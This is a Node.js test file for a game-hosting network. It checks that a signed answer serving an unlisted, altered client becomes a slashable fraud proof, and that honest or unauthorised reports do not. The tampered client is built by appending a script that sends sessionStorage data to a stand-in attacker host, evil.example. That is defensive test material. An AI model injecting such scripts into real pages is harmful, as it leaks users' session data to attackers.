// SPDX-License-Identifier: LicenseRef-Bitcoin-Arena-1.0
// Copyright (c) 2026 The Bitcoin Arena authors. See LICENSE.
// A FALSE CLIENT ON A REAL SEAT (kanban #3983, #3925 step 9, spec §25B.7, protocol 41): a hoster of a round of 41 signs a /play answer whose body is no
// client of the manifest; the answer handed to a seat of the round (POST /served-report) becomes a fraud proof there - the accused's bond from the round's
// census - listed at GET /slashes and handed to the slash starter, and a holder's proof judge (proof-judge.js) says it holds. The honest client, a
// signer outside the census or a round the seat does not hold make no proof.
import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { schnorr } from '@noble/curves/secp256k1.js';
import { openStore } from '../src/store.js';
import { serve } from '../src/server.js';
import { createProofJudge } from '../src/proof-judge.js';
import { roundId } from '../../arena-protocol/src/contracts.js';
import { toHex, fromHex } from '../../arena-protocol/src/hash.js';
import { servedHeader, SERVED_KIND } from '../../arena-protocol/src/served-sig.js';
import { ROCK_PAPER_SCISSORS } from '../../rock-paper-scissors/plugin/rock-paper-scissors.js';
import { testHeadToHeadGame } from './plugins/sign.js';
import { bondedChainSlot, bondedChainFor } from './lock-fixture.js';
import { contractFor, opts } from './window-fixture.js';
import { HOSTED } from './plugins/hosted.js';

const sha = (b) => createHash('sha256').update(b).digest('hex');

async function seatWithRound(protocolVersion) {
  const dir = mkdtempSync(join(tmpdir(), 'client-3983-'));
  const client = Buffer.from('<!doctype html><title>hosted 3983</title><script>1</script>');
  writeFileSync(join(dir, 'client.html'), client);
  const [, core] = [...ROCK_PAPER_SCISSORS.cores][0];
  const g = testHeadToHeadGame({ name: 'client-3983', core, clients: [fromHex(sha(client))], revealWindowMs: 3600000n });
  const reg = { ...g, clientUrls: [pathToFileURL(join(dir, 'client.html')).href] };
  const slot = bondedChainSlot();
  const d = await serve(openStore(':memory:'), { plugins: [...HOSTED, reg], port: 0, ...opts, stakeLocks: slot.port, chainFor: slot.chainFor, randomnessFor: slot.randomnessFor });
  const other = new Uint8Array(32).fill(0x44), otherPk = schnorr.getPublicKey(other);
  const drafted = { ...contractFor([d.round.pubkey, otherPk], 1000n, [`http://127.0.0.1:${d.port}`]), gameId: g.gameId, protocolVersion,
    simCoreHash: fromHex(core.hash), configHash: fromHex([...core.configs.keys()][0]), minScore: 2 };
  const versions = Array.from({ length: 41 }, (_, i) => i + 1);
  const c = { ...drafted, censusRoot: bondedChainFor(drafted.nodes, drafted, slot, { endpoints: [`ws://127.0.0.1:${d.port}`, 'https://other-node.example'],
    hostedGames: [g.gameId], protocolVersions: versions, signers: [d.round.identity.secret, other] }).censusRoot };
  d.round.open(c);
  return { d, c, rid: toHex(roundId(c)), client, other, otherPk, base: `http://127.0.0.1:${d.port}` };
}
const headerBy = (secret, kind, subject, body, time = Math.floor(Date.now() / 1000)) =>
  servedHeader({ kind, subject: fromHex(subject), bodyHash: fromHex(sha(body)), time, nodeKey: schnorr.getPublicKey(secret), sign: (m) => schnorr.sign(m, secret) });

test('#3983 a hoster\'s signed /play answer with a changed client becomes a fraud proof at a seat of the round, and a holder\'s judge says it holds', async () => {
  const { d, rid, client, other, otherPk, base } = await seatWithRound(41);
  const report = async (o) => { const r = await fetch(`${base}/served-report`, { method: 'POST', body: JSON.stringify(o) }); return [r.status, await r.json()]; };
  try {
    const changed = Buffer.concat([client, Buffer.from('<script>fetch("https://evil.example/" + sessionStorage.key)</script>')]);
    // the honest client: nothing to prove
    const [s0, b0] = await report({ round: rid, kind: 1, subject: rid, bodyHash: sha(client), header: headerBy(other, SERVED_KIND.PLAY, rid, client) });
    assert.deepEqual([s0, b0.why], [409, 'the body served is a client the manifest names']);
    // a signer outside the round's census; a round this seat does not hold; a header that does not read
    const stranger = new Uint8Array(32).fill(0x55);
    assert.equal((await report({ round: rid, kind: 1, subject: rid, bodyHash: sha(changed), header: headerBy(stranger, SERVED_KIND.PLAY, rid, changed) }))[0], 409);
    assert.equal((await report({ round: '77'.repeat(32), kind: 1, subject: '77'.repeat(32), bodyHash: sha(changed), header: headerBy(other, SERVED_KIND.PLAY, '77'.repeat(32), changed) }))[0], 404);
    assert.equal((await report({ round: rid, kind: 1, subject: rid, bodyHash: sha(changed), header: 'v1 nonsense' }))[0], 400);
    // the changed client, signed by the hoster: a proof, filed once
    const header = headerBy(other, SERVED_KIND.PLAY, rid, changed);
    const [s1, b1] = await report({ round: rid, kind: 1, subject: rid, bodyHash: sha(changed), header });
    assert.equal(s1, 201, JSON.stringify(b1));
    assert.match(b1.why, /no client the manifest names/);
    assert.equal((await report({ round: rid, kind: 1, subject: rid, bodyHash: sha(changed), header }))[0], 200, 'the same proof again: kept once');
    const listed = await (await fetch(`${base}/slashes`)).json();
    assert.deepEqual(listed.clientSlashes.map((x) => [x.round, x.node, x.proof]), [[rid, toHex(otherPk), b1.proof]]);
    const held = d.round.clientSlashProofs();
    assert.equal(held.length, 1);
    const bytes = d.round.relayGet(Buffer.from(fromHex(b1.proof)));
    assert.ok(bytes, 'the complete proof is kept under its id, as the slash starter reads it');
    // A HOLDER'S JUDGE (proof-judge.js), on this seat's own census and the round's manifest
    const ridBytes = fromHex(rid);
    const judge = createProofJudge({ committeeOf: () => d.roster.committeeFor(ridBytes, 'game'), censusOf: () => d.roster.censusFor(ridBytes),
      manifestOf: () => null, manifestFetch: async () => null });
    const read = judge.read(new Uint8Array(bytes));
    assert.deepEqual([read.ok, read.kind, toHex(read.nodePubkey)], [true, 'client', toHex(otherPk)]);
    // the manifest: the one the seat hosts for that game
    const withManifest = createProofJudge({ committeeOf: () => d.roster.committeeFor(ridBytes, 'game'), censusOf: () => d.roster.censusFor(ridBytes),
      manifestOf: () => ({ clients: [fromHex(sha(client))] }) });
    const v = await withManifest(new Uint8Array(bytes));
    assert.deepEqual([v.verdict, v.held && v.held.offence], [true, 'FALSE_CLIENT'], v.why);
    const noManifest = await judge(new Uint8Array(bytes));
    assert.equal(noManifest.verdict, undefined, 'a holder without the manifest cannot say yet');
    console.log(`proof ${b1.proof.slice(0, 16)} against ${toHex(otherPk).slice(0, 16)}: ${v.why}`);
  } finally { await d.close(); }
});

test('#3983 a round below 41 makes no proof: its client is the frontend\'s', async () => {
  const { d, rid, other, client, base } = await seatWithRound(40);
  try {
    const changed = Buffer.concat([client, Buffer.from('x')]);
    const r = await fetch(`${base}/served-report`, { method: 'POST', body: JSON.stringify({ round: rid, kind: 1, subject: rid, bodyHash: sha(changed), header: headerBy(other, SERVED_KIND.PLAY, rid, changed) }) });
    const b = await r.json();
    assert.equal(r.status, 409); assert.match(b.why, /below protocol 41/);
    assert.equal(d.round.clientSlashProofs().length, 0);
  } finally { await d.close(); }
});
